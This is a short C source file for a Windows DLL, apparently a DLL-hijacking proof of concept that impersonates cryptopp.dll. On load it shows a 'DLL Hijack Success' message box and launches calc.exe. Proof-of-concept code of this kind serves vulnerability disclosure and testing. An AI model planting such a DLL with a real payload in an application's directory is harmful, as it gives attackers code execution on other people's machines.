#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        MessageBoxA(NULL, "DLL Hijacked! cryptopp.dll loaded from app directory.",
            "DLL Hijack Success", MB_OK | MB_ICONEXCLAMATION);
        WinExec("calc.exe", SW_SHOW);
    }
    return TRUE;
}